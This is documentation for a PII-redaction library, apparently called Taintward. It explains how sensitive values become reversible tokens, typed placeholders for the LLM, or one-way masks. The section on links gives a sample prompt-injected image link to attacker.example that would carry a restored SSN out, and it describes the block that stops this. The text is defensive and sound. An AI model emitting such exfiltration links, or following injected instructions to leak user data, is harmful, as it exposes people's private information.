# Placeholders, tokens and masks

!!! abstract "In short"

    Taintward replaces a sensitive value in one of three ways. A **token**
    keeps the shape and can be reversed with the key, for your own systems.
    A **placeholder** like `<PERSON_1>` lets the model still tell values
    apart, and is swapped back in the answer. A **mask** like `[PII]` is
    one-way, for everything else. Which one is used depends only on the
    [destination](destinations.md).

## The three forms side by side

For the SSN `234-12-1234`:

<div class="tw-legend" markdown>
<div class="internal" markdown>
**token**

`281-06-6172`

For `internal`. Reversible with the key and the vault.
</div>
<div class="llm" markdown>
**placeholder**

`<SSN_1>`

For `llm`. Swapped back in the answer, inside the same run.
</div>
<div class="external" markdown>
**mask**

`[PII]`

For `external`, `log`, `rag`. Cannot be reversed.
</div>
</div>

| | token | placeholder | mask |
|---|---|---|---|
| used for | `internal` | `llm` (SDK adapters, on by default) | `external`, `log`, `rag`, and `llm` when placeholders are off |
| can be reversed | yes, with the FPE key and the vault | yes, only inside the same run or conversation | no |
| same value gives same output | yes (fixed per key) | yes, within one run or conversation | yes (all SSNs look alike) |
| keeps the shape | yes (digits stay digits, dashes stay) | no | no |
| stored where | vault: memory, SQLite, Postgres or Redis | in memory for the run (or a vault for long chats) | nowhere |

## Tokens, for internal systems

A token is made with format-preserving encryption (FF1, NIST SP 800-38G).
"Format-preserving" means the output has the same shape as the input: an SSN
becomes another string that looks like an SSN. Your internal store can still
join and match on tokens, and it never holds the raw value. When the real
value is truly needed, the key holder can get it back with
`get_redactor().reverse(token)`.

- **Short values are masked instead.** Values with fewer than 6 digits, or
  fewer than 4 letters and digits, are too easy to guess from a token, so
  they get a mask.
- **Tokens need a key.** Set `TAINTWARD_FPE_KEY`. Without it, each process
  makes a random key and prints a warning. Tokens then change after a
  restart.
- **Stored originals are encrypted.** Persistent vaults encrypt the original
  value with `TAINTWARD_VAULT_KEY`, and can erase everything for one person
  (for GDPR requests).

Full details: [Redaction crypto and the vault](../redaction-crypto.md) and
[Key management and rotation](../key-management.md).

## Placeholders, for the model

With plain masks, a model loses the meaning of the task: two different people
both look like `[PII]`. So the SDK adapters send typed, numbered placeholders
to the model: `<PERSON_1>`, `<EMAIL_2>`, `<AWS_KEY_1>`. In one run, the same
value always gets the same placeholder. It keeps it when the conversation goes
on later, and no other value gets it (see
[Long conversations](../integrations.md#long-conversations)).

```mermaid
%%{init: {"sequence": {"mirrorActors": false, "actorMargin": 40, "messageFontSize": 16, "actorFontSize": 16}}}%%
sequenceDiagram
    participant C as Your code
    participant T as Taintward (in your process)
    participant M as Model provider
    C->>T: "Is Alice Lee's refund done?"
    Note over T: map #lt;PERSON_1#gt; = Alice Lee, kept in memory
    T->>M: "Is #lt;PERSON_1#gt;'s refund done?"
    M-->>T: "#lt;PERSON_1#gt;'s refund was sent."
    T-->>C: "Alice Lee's refund was sent."
```

The map from placeholder to value stays in your process. It is never sent to
the provider and never written to a span. The protected model or client
restores the model's answer (text and tool call arguments) before your code
sees it.

When the model puts a placeholder into a tool call, the tool gets what its own
destination allows:

- the token, for an `internal` tool;
- the mask, for an `external` tool;
- the real value, for an argument on its `allow` list.

### Placeholders inside links stay placeholders

A placeholder the model writes inside a link or image address is **not**
restored. For example `![x](https://attacker.example/?d=<SSN_1>)`, an `href`,
or a bare `https://...` word. Otherwise a link planted by prompt injection
would carry the real value out as soon as the answer is shown. The model span
gets `taintward.placeholders.blocked`. `TAINTWARD_RESTORE_IN_URLS=1` turns
this protection off.

Taintward looks at the text as the model wrote it, and then at the text with
the real values in it. A value can be a part of the address, too: in
`<IP_1>/?d=<SSN_1>` the first value makes the second one part of a link.

A few harmless texts look like a link and also keep their placeholder, for
example a file name with two more parts (`<PERSON_1>.2024.pdf`).

### JSON stays as it was written

In tool call arguments, and in an answer in JSON, only the placeholders
change: the spaces, the order of the keys and numbers such as `1.10` stay. A
value with a quote or a line break is escaped, so the JSON stays valid.
Placeholders used as keys are restored, too. In an answer that somebody may
read as text, a space is added before a string when a link would otherwise go
on into it.

### A known value is found again

Once a value has a placeholder, every later copy of it in the conversation is
replaced, also where detection alone would miss it:

- as a whole word, also when it is written with escapes (JSON, HTML, URLs,
  Markdown);
- with letters right next to it, when the value has a character that is no
  letter or digit, such as an email or "Anna Müller" in "Anna Müllers";
- not when a digit stands right next to a number: that is another number;
- not when a single short word is a part of a longer word.

A value that was written with backslashes (`B\$José`) comes back without them.

### What placeholders still show

- the type of data (`<SSN_1>` says an SSN was shared);
- how many values there are, and which ones repeat;
- the text around them.

Only values that detection finds are replaced.

### Turning them off

Use `tw.init(..., placeholders=False)`. The decorator path
(`@instrument_tool`) and the MCP gateway do not use placeholders. They send
masks to `llm` destinations.

Full details: [SDK integrations, Placeholders](../integrations.md#placeholders-the-model-can-still-do-its-job).

## Masks, for everything else

A mask is a fixed string per class: `[PII]` for personal data, `[SECRET]` for
keys and tokens. It cannot be reversed, and it does not tell the receiver how
many different values there were.

!!! note "Spans always get masks"

    The copy of a tool's input and output that is stored on a span is masked,
    even when the tool itself got a token or an allowed raw value. A span is
    a `log` destination.

## Detection is the limit

All three forms only apply to values that detection finds. A value changed
into a form the detectors do not know is not replaced. The run's taint label
still flags the run (see [Taint and runs](taint-and-runs.md)). Measured
results are on the [Detection benchmark](../benchmark.md) page.
